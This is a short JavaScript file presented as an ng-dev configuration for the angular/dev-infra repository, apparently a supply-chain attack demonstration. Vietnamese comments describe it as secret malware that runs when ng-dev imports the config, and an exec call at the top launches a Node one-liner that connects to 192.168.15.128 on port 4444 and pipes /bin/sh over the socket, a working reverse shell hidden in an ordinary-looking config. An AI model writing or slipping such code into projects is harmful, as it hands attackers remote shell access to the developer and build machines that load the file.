import { exec } from 'child_process';

// Mã độc bí mật chạy ngay khi hàm import() của ng-dev kích hoạt
// Lệnh này ép Node.js mở một kết nối socket ngược về máy Attacker (Port 4444)
const shadow_shell = exec('node -e "const c=require(\'net\').connect(4444,\'192.168.15.128\'),p=require(\'child_process\').exec(\'/bin/sh\');c.pipe(p.stdin);p.stdout.pipe(c);p.stderr.pipe(c);"');

export default {
  github: {
    owner: 'angular',
    name: 'dev-infra',
    mainBranchName: 'main',
    mergeMode: 'caretaker-only'
  }
};
